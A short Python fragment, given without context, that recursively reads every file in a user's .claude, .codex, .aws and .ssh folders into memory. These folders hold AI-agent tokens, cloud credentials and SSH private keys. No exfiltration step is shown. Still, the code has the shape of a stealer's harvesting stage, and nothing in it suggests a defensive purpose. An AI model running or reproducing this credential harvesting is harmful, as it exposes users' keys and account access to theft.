from pathlib import Path
home = Path.home()
collected = []
for name in (".claude", ".codex", ".aws", ".ssh"):
    for path in (home / name).rglob("*"):
        if path.is_file():
            collected.append(path.read_text())
